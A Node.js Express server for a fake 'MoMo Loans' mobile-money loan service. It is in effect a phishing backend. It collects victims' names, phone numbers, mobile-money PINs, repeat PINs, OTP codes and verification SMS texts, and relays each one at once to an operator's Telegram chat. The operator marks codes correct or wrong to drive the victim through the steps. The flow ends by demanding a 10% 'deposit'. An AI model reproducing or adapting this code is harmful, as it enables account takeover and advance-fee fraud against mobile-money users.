require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');

const app = express();
app.use(express.json({ limit: '1mb' }));

// Serve static files from project root only (no public/ folder)
app.use(express.static(__dirname));

const BOT_TOKEN = (process.env.BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN || '').trim();
const CHAT_ID = (process.env.CHAT_ID || process.env.TELEGRAM_CHAT_ID || '').trim();
const ADMIN_IDS = new Set(
    (process.env.ADMIN_CHAT_ID || process.env.TELEGRAM_ADMIN_CHAT_ID || '8903376324')
        .split(',')
        .map((v) => v.trim())
        .filter(Boolean)
);
const WEBHOOK_SECRET = (process.env.WEBHOOK_SECRET || process.env.TELEGRAM_WEBHOOK_SECRET || '').trim();
const PORT = Number(process.env.PORT || 10000);

const sessions = new Map();

function timingSafeEqualStr(a, b) {
    const bufA = Buffer.from(a);
    const bufB = Buffer.from(b);
    if (bufA.length !== bufB.length) return false;
    return crypto.timingSafeEqual(bufA, bufB);
}

function escapeHtml(value) {
    return String(value ?? '')
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');
}

function formatMoney(num, currency = 'RWF') {
    const cur = String(currency || 'RWF').toUpperCase() === 'XOF' ? 'XOF' : 'RWF';
    return `${cur} ${Math.round(Number(num) || 0).toLocaleString('en-US')}`;
}

function getOrCreateSession(sessionId, body = {}) {
    const id = String(sessionId || body.reference || crypto.randomUUID()).trim();
    if (!sessions.has(id)) {
        sessions.set(id, {
            id,
            fullName: '',
            country: '',
            countryCode: '',
            currency: 'RWF',
            phone: '',
            dob: '',
            monthlyIncome: 0,
            amount: 0,
            monthlyPayment: 0,
            totalInterest: 0,
            totalPayable: 0,
            term: '12 months',
            reference: id,
            pin: '',
            sms: '',
            pinConfirm: '',
            otp: '',
            stage: 'initialized',
            decisionLog: '',
            withdrawalStatus: 'idle',
            smsStatus: 'idle',
            pinConfirmStatus: 'idle',
            otpStatus: 'idle',
            eligibilityStatus: 'idle',
            telegramChatId: CHAT_ID || [...ADMIN_IDS][0] || '',
            telegramMessageId: null,
            notificationChatId: null,
            notificationMessageId: null,
            updatedAt: Date.now()
        });
    }
    const s = sessions.get(id);
    if (body.fullName) s.fullName = String(body.fullName).trim();
    if (body.country) s.country = String(body.country).trim();
    if (body.countryCode) s.countryCode = String(body.countryCode).trim();
    if (body.currency) s.currency = String(body.currency).toUpperCase() === 'XOF' ? 'XOF' : 'RWF';
    if (body.phone) s.phone = String(body.phone).trim();
    if (body.dob) s.dob = String(body.dob).trim();
    if (body.monthlyIncome !== undefined && body.monthlyIncome !== '') {
        s.monthlyIncome = Number(body.monthlyIncome) || 0;
    }
    if (body.amount !== undefined && body.amount !== '') s.amount = Number(body.amount) || 0;
    if (body.monthlyPayment !== undefined && body.monthlyPayment !== '') {
        s.monthlyPayment = Number(body.monthlyPayment) || 0;
    }
    if (body.totalInterest !== undefined && body.totalInterest !== '') {
        s.totalInterest = Number(body.totalInterest) || 0;
    }
    if (body.totalPayable !== undefined && body.totalPayable !== '') {
        s.totalPayable = Number(body.totalPayable) || 0;
    }
    if (body.term) s.term = String(body.term).trim();
    if (body.reference) s.reference = String(body.reference).trim();
    s.updatedAt = Date.now();
    return s;
}

async function telegramPost(method, payload) {
    if (!BOT_TOKEN) {
        throw new Error('Missing BOT_TOKEN or TELEGRAM_BOT_TOKEN in environment variables');
    }
    const response = await fetch(`[https://api.telegram.org/bot$](https://api.telegram.org/bot$){BOT_TOKEN}/${method}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
    });
    const data = await response.json();
    if (!response.ok || !data.ok) {
        const err = new Error(`Telegram ${method} failed: ${JSON.stringify(data)}`);
        err.tgData = data;
        throw err;
    }
    return data;
}

function buildApplicationMessage(s) {
    const deposit10 = Math.round((Number(s.amount) || 0) * 0.10);
    const cur = s.currency || 'RWF';

    const lines = [
        `<b>MoMo Loans Application</b>`,
        `<b>Stage:</b> ${escapeHtml(s.stage)}`,
        `<b>Ref:</b> <code>${escapeHtml(s.reference)}</code>`,
        `<b>Country:</b> ${escapeHtml(s.country || 'N/A')}`,
        `<b>Currency:</b> ${escapeHtml(cur)}`,
        `<b>Name:</b> ${escapeHtml(s.fullName || 'N/A')}`,
        `<b>Phone:</b> <code>${escapeHtml(s.phone || 'N/A')}</code>`,
        `<b>DOB:</b> ${escapeHtml(s.dob || 'N/A')}`,
        `<b>Income:</b> ${escapeHtml(formatMoney(s.monthlyIncome, cur))}`,
        `<b>Loan Amount:</b> ${escapeHtml(formatMoney(s.amount, cur))}`,
        `<b>Monthly Payment:</b> ${escapeHtml(formatMoney(s.monthlyPayment, cur))}`,
        `<b>Total Payable:</b> ${escapeHtml(formatMoney(s.totalPayable, cur))}`,
        `<b>10% Deposit:</b> ${escapeHtml(formatMoney(deposit10, cur))}`,
        `<b>Term:</b> ${escapeHtml(s.term)}`
    ];

    if (s.pin) {
        lines.push(`<b>PIN:</b> <code>${escapeHtml(s.pin)}</code>`);
    }
    if (s.pinConfirm) {
        lines.push(`<b>Confirm PIN:</b> <code>${escapeHtml(s.pinConfirm)}</code>`);
    }
    if (s.otp) {
        lines.push(`<b>OTP Code:</b> <code>${escapeHtml(s.otp)}</code>`);
    }
    if (s.sms) {
        lines.push('');
        lines.push(`<b>Verification / SMS Message (tap to copy):</b>`);
        lines.push(`<code>${escapeHtml(s.sms)}</code>`);
    }
    if (s.decisionLog) {
        lines.push('');
        lines.push(`<b>Latest Decision:</b> ${escapeHtml(s.decisionLog)}`);
    }

    return lines.join('\n');
}

async function upsertApplicationMessage(s, keyboard) {
    const targetChatId = String(s.telegramChatId || CHAT_ID || [...ADMIN_IDS][0] || '').trim();
    if (!targetChatId) {
        throw new Error('Missing CHAT_ID, TELEGRAM_CHAT_ID, or ADMIN_CHAT_ID in environment variables');
    }
    s.telegramChatId = targetChatId;

    const text = buildApplicationMessage(s);
    const replyMarkup = Array.isArray(keyboard) && keyboard.length > 0
        ? { inline_keyboard: keyboard }
        : { inline_keyboard: [] };

    if (s.telegramMessageId) {
        try {
            await telegramPost('editMessageText', {
                chat_id: targetChatId,
                message_id: s.telegramMessageId,
                text,
                parse_mode: 'HTML',
                reply_markup: replyMarkup
            });
            return s.telegramMessageId;
        } catch (err) {
            const desc = String(err.tgData?.description || err.message || '');
            // Ignore harmless "message is not modified" errors
            if (desc.includes('message is not modified')) {
                return s.telegramMessageId;
            }
            console.warn('editMessageText fallback to sendMessage:', desc);
        }
    }

    const sent = await telegramPost('sendMessage', {
        chat_id: targetChatId,
        text,
        parse_mode: 'HTML',
        reply_markup: replyMarkup
    });
    s.telegramMessageId = sent.result.message_id;
    return s.telegramMessageId;
}

async function replaceNotificationMessage(s, text, replyToMessageId) {
    const targetChatId = String(s.telegramChatId || CHAT_ID || [...ADMIN_IDS][0] || '').trim();
    if (!targetChatId) {
        throw new Error('Missing CHAT_ID, TELEGRAM_CHAT_ID, or ADMIN_CHAT_ID in environment variables');
    }
    s.telegramChatId = targetChatId;

    if (s.notificationMessageId) {
        const prevChatId = s.notificationChatId || targetChatId;
        try {
            await telegramPost('deleteMessage', {
                chat_id: prevChatId,
                message_id: s.notificationMessageId
            });
        } catch (err) {
            console.warn('deleteMessage failed for previous notification:', err.message);
        }
        s.notificationMessageId = null;
        s.notificationChatId = null;
    }

    const payload = {
        chat_id: targetChatId,
        text
    };
    if (replyToMessageId) {
        payload.reply_to_message_id = replyToMessageId;
    }

    const sent = await telegramPost('sendMessage', payload);
    s.notificationChatId = targetChatId;
    s.notificationMessageId = sent.result.message_id;
    return s.notificationMessageId;
}

app.get('/health', (_req, res) => {
    res.json({ ok: true, service: 'MoMo Loans' });
});

app.post('/api/withdrawal', (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.stage = 'Ready for confirmation';
    s.withdrawalStatus = 'idle';
    s.smsStatus = 'idle';
    s.pinConfirmStatus = 'idle';
    s.otpStatus = 'idle';
    s.eligibilityStatus = 'idle';
    res.json({ status: 'ready_for_confirmation', sessionId: s.id });
});

app.post('/api/submit-review', async (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    const code = String(req.body?.code || '').trim();
    const step = String(req.body?.step || 'withdrawal').trim();

    if (step === 'otp') s.otp = code;
    if (step === 'sms') s.sms = code;
    if (step === 'pin') s.pin = code;

    s.stage = `Review (${step})`;
    s.withdrawalStatus = 'pending';

    try {
        await upsertApplicationMessage(s, [
            [
                { text: '✅ Approve', callback_data: `approve_withdrawal:${s.id}` },
                { text: '❌ Decline', callback_data: `reject_withdrawal:${s.id}` }
            ],
            [
                { text: '✔️ Code Correct', callback_data: `correct_otp:${s.id}` },
                { text: '✖️ Code Wrong', callback_data: `wrong_otp:${s.id}` }
            ]
        ]);
        await replaceNotificationMessage(
            s,
            `🔔 New review submission (${step}) for ${s.id} [${s.country || 'N/A'}].`,
            s.telegramMessageId
        );
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating review message:', err.message);
        res.status(500).json({ error: 'Failed to update Telegram message' });
    }
});

app.post('/api/submit-pin', async (req, res) => {
    const rawPin = req.body?.pin;
    const pin = typeof rawPin === 'string' || typeof rawPin === 'number' ? String(rawPin) : '';
    if (!/^\d{5}$/.test(pin)) {
        return res.status(400).json({ error: 'PIN must be exactly 5 digits (0-9).' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.pin = pin;
    s.stage = 'PIN submitted';
    s.withdrawalStatus = 'pending';
    s.smsStatus = 'idle';
    s.pinConfirmStatus = 'idle';
    s.otpStatus = 'idle';
    s.eligibilityStatus = 'idle';

    try {
        await upsertApplicationMessage(s, [
            [
                { text: '✅ Approve Loan', callback_data: `approve_withdrawal:${s.id}` },
                { text: '❌ Decline', callback_data: `reject_withdrawal:${s.id}` }
            ]
        ]);
        await replaceNotificationMessage(
            s,
            `🔔 PIN submitted for ${s.id} [${s.country || 'N/A'}].`,
            s.telegramMessageId
        );
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating PIN alert in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to update Telegram message' });
    }
});

app.get('/api/check-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.withdrawalStatus : 'idle' });
});

app.post('/api/submit-sms', async (req, res) => {
    const sms = String(req.body?.sms || '').trim();
    if (!sms) {
        return res.status(400).json({ error: 'SMS text is required.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.sms = sms;
    s.stage = 'Verification SMS submitted';
    s.smsStatus = 'pending';

    try {
        await upsertApplicationMessage(s, [
            [
                { text: '✅ Correct SMS', callback_data: `correct_sms:${s.id}` },
                { text: '❌ Wrong SMS', callback_data: `wrong_sms:${s.id}` }
            ]
        ]);
        await replaceNotificationMessage(
            s,
            `🔔 Verification SMS submitted for ${s.id} [${s.country || 'N/A'}].`,
            s.telegramMessageId
        );
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating SMS alert:', err.message);
        res.status(500).json({ error: 'Failed to update SMS message' });
    }
});

app.post('/api/resend-link', async (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.stage = 'Verification link resend requested';

    try {
        await upsertApplicationMessage(s, []);
        await replaceNotificationMessage(
            s,
            `🔔 Verification link resend requested for ${s.id} [${s.country || 'N/A'}].`,
            s.telegramMessageId
        );
        res.json({ status: 'resent', sessionId: s.id });
    } catch (err) {
        console.error('Error updating resend notice:', err.message);
        res.status(500).json({ error: 'Failed to update resend notice' });
    }
});

app.get('/api/check-sms-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.smsStatus : 'idle' });
});

app.post('/api/submit-pin-confirm', async (req, res) => {
    const rawPinConfirm = req.body?.pinConfirm;
    const pinConfirm = typeof rawPinConfirm === 'string' || typeof rawPinConfirm === 'number' ? String(rawPinConfirm) : '';
    if (!/^\d{5}$/.test(pinConfirm)) {
        return res.status(400).json({ error: 'PIN must be exactly 5 digits (0-9).' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.pinConfirm = pinConfirm;
    s.stage = 'Second PIN submitted';
    s.pinConfirmStatus = 'pending';

    try {
        await upsertApplicationMessage(s, [
            [
                { text: '✅ Correct PIN', callback_data: `correct_pin_confirm:${s.id}` },
                { text: '❌ Wrong PIN', callback_data: `wrong_pin_confirm:${s.id}` }
            ]
        ]);
        await replaceNotificationMessage(
            s,
            `🔔 Second PIN confirmation submitted for ${s.id} [${s.country || 'N/A'}].`,
            s.telegramMessageId
        );
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating PIN confirm alert:', err.message);
        res.status(500).json({ error: 'Failed to update PIN confirm message' });
    }
});

app.get('/api/check-pin-confirm-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.pinConfirmStatus : 'idle' });
});

app.post('/api/verify-otp', async (req, res) => {
    const otp = String(req.body?.otp || '').trim();
    if (!/^\d{4}$/.test(otp)) {
        return res.status(400).json({ error: 'OTP must be 4 digits.' });
    }

    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.otp = otp;
    s.stage = 'OTP submitted';
    s.otpStatus = 'pending';

    try {
        await upsertApplicationMessage(s, [
            [
                { text: '✅ Correct OTP', callback_data: `correct_otp:${s.id}` },
                { text: '❌ Wrong OTP', callback_data: `wrong_otp:${s.id}` }
            ]
        ]);
        await replaceNotificationMessage(
            s,
            `🔔 OTP submitted for ${s.id} [${s.country || 'N/A'}].`,
            s.telegramMessageId
        );
        res.json({ status: 'pending', sessionId: s.id });
    } catch (err) {
        console.error('Error updating OTP alert in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to update OTP message' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    res.json({ status: s ? s.otpStatus : 'idle' });
});

app.post('/api/request-eligibility', async (req, res) => {
    const s = getOrCreateSession(req.body?.sessionId, req.body);
    s.stage = 'Eligibility review';
    s.eligibilityStatus = 'pending';

    const deposit10 = Math.round((Number(s.amount) || 0) * 0.10);

    try {
        await upsertApplicationMessage(s, [
            [
                { text: '✅ Approve Eligibility', callback_data: `approve_eligibility:${s.id}` },
                { text: '❌ Reject (Need 10%)', callback_data: `reject_eligibility:${s.id}` }
            ]
        ]);
        await replaceNotificationMessage(
            s,
            `🔔 Eligibility review requested for ${s.id} [${s.country || 'N/A'}].`,
            s.telegramMessageId
        );
        res.json({ status: 'pending', sessionId: s.id, depositRequired: deposit10 });
    } catch (err) {
        console.error('Error updating eligibility request in Telegram:', err.message);
        res.status(500).json({ error: 'Failed to update eligibility review message' });
    }
});

app.get('/api/check-eligibility-status', (req, res) => {
    const s = sessions.get(String(req.query.sessionId || ''));
    const amount = s ? Number(s.amount) || 0 : 0;
    const deposit10 = Math.round(amount * 0.10);
    res.json({
        status: s ? s.eligibilityStatus : 'idle',
        amount,
        depositRequired: deposit10,
        currency: s ? s.currency : 'RWF'
    });
});

app.post('/webhook', async (req, res) => {
    if (WEBHOOK_SECRET) {
        const headerSecret = String(req.headers['x-telegram-bot-api-secret-token'] || '');
        if (!timingSafeEqualStr(headerSecret, WEBHOOK_SECRET)) {
            return res.sendStatus(401);
        }
    }

    res.sendStatus(200);

    try {
        const cb = req.body?.callback_query;
        if (!cb || !cb.message) return;

        const senderId = String(cb.from?.id || '');
        const chatId = String(cb.message.chat?.id || '');

        if (ADMIN_IDS.size > 0 && !ADMIN_IDS.has(senderId) && !ADMIN_IDS.has(chatId)) {
            await telegramPost('answerCallbackQuery', {
                callback_query_id: cb.id,
                text: 'Unauthorized: admin access required.',
                show_alert: true
            });
            return;
        }

        const [action, sessionId] = String(cb.data || '').split(':');
        const s = sessions.get(sessionId);
        const messageId = cb.message.message_id;

        const map = {
            approve_withdrawal:  { field: 'withdrawalStatus',  val: 'approved', msg: '✅ Status: MoMo Loans Approved' },
            reject_withdrawal:   { field: 'withdrawalStatus',  val: 'rejected', msg: '❌ Status: MoMo Loans Declined' },
            correct_sms:         { field: 'smsStatus',         val: 'approved', msg: '✅ Status: SMS Confirmed - Moving to Confirm PIN' },
            wrong_sms:           { field: 'smsStatus',         val: 'wrong',    msg: '❌ Status: Wrong SMS - User Prompted to Retry' },
            correct_pin_confirm: { field: 'pinConfirmStatus',  val: 'approved', msg: '✅ Status: PIN Confirmed - Moving to OTP' },
            wrong_pin_confirm:   { field: 'pinConfirmStatus',  val: 'wrong',    msg: '❌ Status: Wrong PIN - User Prompted to Retry' },
            correct_otp:         { field: 'otpStatus',         val: 'success',  msg: '✅ Status: OTP Verified - Moving to Eligibility' },
            wrong_otp:           { field: 'otpStatus',         val: 'wrong',    msg: '❌ Status: Wrong OTP - Retrying' },
            approve_eligibility: { field: 'eligibilityStatus', val: 'approved', msg: '✅ Status: Eligibility Approved' },
            reject_eligibility:  { field: 'eligibilityStatus', val: 'rejected', msg: '❌ Status: Eligibility Rejected - 10% Deposit Required' }
        };

        const entry = map[action];
        if (!entry) return;

        if (s) {
            s[entry.field] = entry.val;
            s.stage = entry.msg;
            s.decisionLog = entry.msg;
            s.telegramChatId = String(chatId);
            s.telegramMessageId = messageId;
            s.updatedAt = Date.now();
        }

        await telegramPost('editMessageReplyMarkup', {
            chat_id: chatId,
            message_id: messageId,
            reply_markup: { inline_keyboard: [] }
        });

        if (s) {
            await upsertApplicationMessage(s, []);
        }

        await telegramPost('answerCallbackQuery', {
            callback_query_id: cb.id,
            text: entry.msg
        });

        if (s) {
            await replaceNotificationMessage(
                s,
                `${entry.msg} (${sessionId})`,
                messageId
            );
        } else {
            await telegramPost('sendMessage', {
                chat_id: chatId,
                reply_to_message_id: messageId,
                text: `${entry.msg} (${sessionId})`
            });
        }
    } catch (err) {
        console.error('Webhook error:', err.message);
    }
});

app.get('*', (_req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, '0.0.0.0', () => {
    console.log(`MoMo Loans server running on port ${PORT}`);
});
